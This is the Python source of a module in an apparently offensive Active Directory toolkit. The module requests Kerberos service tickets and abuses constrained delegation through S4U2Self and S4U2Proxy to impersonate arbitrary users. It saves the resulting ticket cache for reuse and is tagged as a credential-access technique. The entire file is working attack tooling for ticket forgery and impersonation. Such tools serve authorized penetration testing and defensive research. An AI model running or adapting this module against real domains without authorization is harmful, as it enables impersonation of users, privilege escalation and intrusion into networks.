"""kerberos.get-st — request a Service Ticket for an SPN, or abuse
constrained delegation (S4U2Self + S4U2Proxy) with --impersonate, and
save it as a ccache file ready for -k/--kerberos (DESIGN.md §5 credential-
access). Mirrors Impacket's getST.py — plain TGS-REQ and the
S4U2Self/S4U2Proxy constrained-delegation path only; its DMSA/U2U/
-additional-ticket/-altservice/-force-forwardable/-renew flags aren't
implemented (see proto/kerberos_client.py's get_st() docstring).

READ_ONLY: nothing is written to AD — the only write is the local ccache
file, same as kerberos.get-tgt.
"""
from __future__ import annotations

import os

from froot.core.module import Finding, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.kerberos_client import KerberosRoastError, get_st, save_ccache_tgs


class GetStModule(Module):
    id = "kerberos.get-st"
    phase = Phase.CREDACCESS
    attack_ids = ("T1558", "T1134.001")
    summary = "Request a Service Ticket for --spn, or abuse constrained delegation with --impersonate"
    mirrors = "Impacket getST.py"
    requires = ("VALID_CREDENTIAL",)
    options = (
        (("--spn",), {"required": True, "help": "SPN (service/host) to request the ticket for"}),
        (("--impersonate",), {"default": None,
                               "help": "user to impersonate via S4U2Self/S4U2Proxy (needs constrained delegation rights to --spn)"}),
        (("--self",), {"is_flag": True, "default": False,
                        "help": "stop after S4U2Self — only with --impersonate (mirrors getST.py's -self)"}),
        (("--out",), {"default": None, "help": "ccache output path (default: <username or --impersonate>.ccache)"}),
    )

    def help_text(self) -> str:
        return super().help_text().replace(f"froot {self.phase.value} ", "froot kerberos ", 1)

    def _out_path(self, ctx: ModuleContext) -> str:
        identity = ctx.params["impersonate"] or ctx.auth.username
        return ctx.params["out"] or f"{identity}.ccache"

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        if ctx.params["self"] and not ctx.params["impersonate"]:
            return ModuleResult(findings=[Finding(summary="--self only makes sense with --impersonate")])

        out_path = self._out_path(ctx)
        try:
            ticket, old_session_key = get_st(
                target, ctx.auth, ctx.params["spn"],
                impersonate=ctx.params["impersonate"], self_only=ctx.params["self"],
            )
        except KerberosRoastError as exc:
            return ModuleResult(findings=[Finding(summary=f"get-st failed: {exc}", severity="low")])

        save_ccache_tgs(ticket, old_session_key, out_path)

        if ctx.params["impersonate"] and ctx.params["self"]:
            kind = f"S4U2Self ticket impersonating {ctx.params['impersonate']} (not yet usable against --spn)"
        elif ctx.params["impersonate"]:
            kind = f"Service Ticket for {ctx.params['spn']} impersonating {ctx.params['impersonate']}"
        else:
            kind = f"Service Ticket for {ctx.params['spn']}"

        return ModuleResult(
            findings=[
                Finding(
                    summary=f"saved {kind} to {out_path} "
                            f"(export KRB5CCNAME={os.path.abspath(out_path)} to use it with -k)",
                    severity="high" if ctx.params["impersonate"] else "info", data={"path": out_path},
                )
            ]
        )

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        out_path = self._out_path(ctx)
        if ctx.params["impersonate"]:
            action = "would S4U2Self" + ("" if ctx.params["self"] else "+S4U2Proxy")
            summary = f"{action} impersonate {ctx.params['impersonate']} against {ctx.params['spn']} and save to {out_path}"
        else:
            summary = f"would request a Service Ticket for {ctx.params['spn']} and save it to {out_path}"
        return ModuleResult(findings=[Finding(summary=summary)])


default_registry.register(GetStModule())
